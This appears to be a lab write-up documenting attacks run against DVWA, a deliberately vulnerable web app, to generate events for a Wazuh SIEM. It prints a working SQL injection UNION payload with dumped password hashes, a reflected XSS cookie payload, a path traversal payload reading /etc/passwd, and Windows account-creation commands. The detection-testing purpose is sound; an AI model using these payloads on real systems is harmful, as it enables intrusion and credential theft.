# Attack steps

Everything here was run inside an isolated lab against machines I own. DVWA is built to be attacked for practice. Do not point any of this at systems you do not have permission to test.

DVWA security level: **Low**. All attacks are authenticated. See the session note at the end.

## 1. Recon with nmap

```bash
# Find live hosts on the lab subnet
nmap -sn 192.168.64.0/24
```

Host discovery returned the live lab hosts: the Mac host gateway (`.1`), the SIEM (`.2`) and Kali (`.4`). The Windows endpoint (`.3`) was powered off during this capture, so it did not answer — see [../evidence/attack-output.txt](../evidence/attack-output.txt).

A full TCP port scan of a host (`nmap -p- 192.168.64.3`) is the obvious next step, but I have not captured it with the Windows VM up, so I am not claiming a result for it here.

## 2. SQL injection (DVWA, SQL Injection page)

The "User ID" field is put straight into a query like:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```

Payload:

```text
1' UNION SELECT user, password FROM users-- -
```

The `-- -` at the end is a SQL comment with a trailing character, so the rest of the original query is ignored. (An earlier `-- ` without the trailing character failed, because the form stripped the trailing space; `#` also works.)

Result: five accounts with their MD5 password hashes.

```
admin    5f4dcc3b5aa765d61d8327deb882cf99   -> password
gordonb  e99a18c428cb38d5f260853678922e03   -> abc123
1337     8d3533d75ae2c3966d7e0d4fcc69216b   -> charley
pablo    0d107d09f5bbe40cade3de5c71e9e9b7   -> letmein
smithy   5f4dcc3b5aa765d61d8327deb882cf99   -> password
```

The cleartext on the right is the known DVWA default for each hash (an MD5 lookup), which is the point: unsalted MD5 hashes are trivially reversible.

## 3. Reflected XSS (DVWA, XSS Reflected page)

```text
<script>alert(document.cookie)</script>
```

The page echoes the `name` parameter straight back into the HTML, so the script tag comes back unescaped in the response.

## 4. Path traversal / local file inclusion (DVWA, File Inclusion page)

```text
?page=../../../../../../etc/passwd
```

Six `../` are needed to climb from the DVWA `vulnerabilities/fi/` directory to the filesystem root. The absolute path `?page=/etc/passwd` also works at Low. The response contains the real `/etc/passwd`, starting with `root:x:0:0:root:/root:/bin/bash`.

## 5. Account changes on Windows (admin PowerShell)

Run on the Windows endpoint while its VM is up:

```powershell
net user labtest P@ssw0rd123! /add     # Security event 4720: account created
net user labtest /delete               # Security event 4726: account deleted
```

## The session note that makes or breaks this

DVWA will not let you reach the vulnerable pages unless you are logged in and have set a security level. If you fire the payloads with no session, every request returns **HTTP 302** and redirects to `login.php`, so nothing is tested and nothing is detected. My first attempts did exactly this.

The working order, carried through one cookie jar:

1. GET `login.php`, scrape the `user_token`, POST `username=admin&password=password&Login=Login&user_token=...`. A successful login redirects to `index.php`.
2. POST `security.php` with `security=low` and its own `user_token` to set the security cookie.
3. Now send the attack requests. They return **200** and the payloads execute.

The full authenticated run is in [../scripts/run-attacks.sh](../scripts/run-attacks.sh), and its real output is in [../evidence/attack-output.txt](../evidence/attack-output.txt).

## What to look for in Wazuh

- **Threat Hunting / Security events**, filtered to the Kali agent: web-attack alerts for the SQL injection, XSS and traversal requests, built from the forwarded `/opt/dvwa-logs/access.log`.
- **Windows agent events**: 4720 and 4726 from the Security channel, plus Sysmon process-creation events (event ID 1) for `net.exe`.
